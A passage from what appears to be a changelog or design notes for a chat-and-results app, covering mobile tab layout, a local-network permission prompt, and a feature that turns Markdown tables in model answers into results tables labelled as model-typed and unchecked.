    the native bar and home indicator and, below `lg`, shows Chat or
    Results with a tab switch; the URL examples are LAN addresses in the
    app. `NSLocalNetworkUsageDescription` added for the LAN permission
    prompt. A Show or Open in the transcript switches to the Results tab
    (it opened a hidden tab before).

32. **Answer tables to results** (2026-11-29, asked for by Patrick). A
    Markdown table in an answer has **Open in results**: the browser makes
    it a dataset (`results/answerTable.ts`; a column is a number column when
    every filled cell reads as one, `$1,234.56`, `(12)`, `12.5%`, `40 EUR`,
    a date column when every cell is a date, else text) and opens it as a
    table tab, so the Table/Chart toggle and exports work on it. This is
    the one result whose figures the model typed, an exception to §6's
    "the model never supplies values": its provenance says "as typed (not
    checked against your books)", and it can't be saved as a report (no
    steps to rerun). Memory only, cleared with the chat.
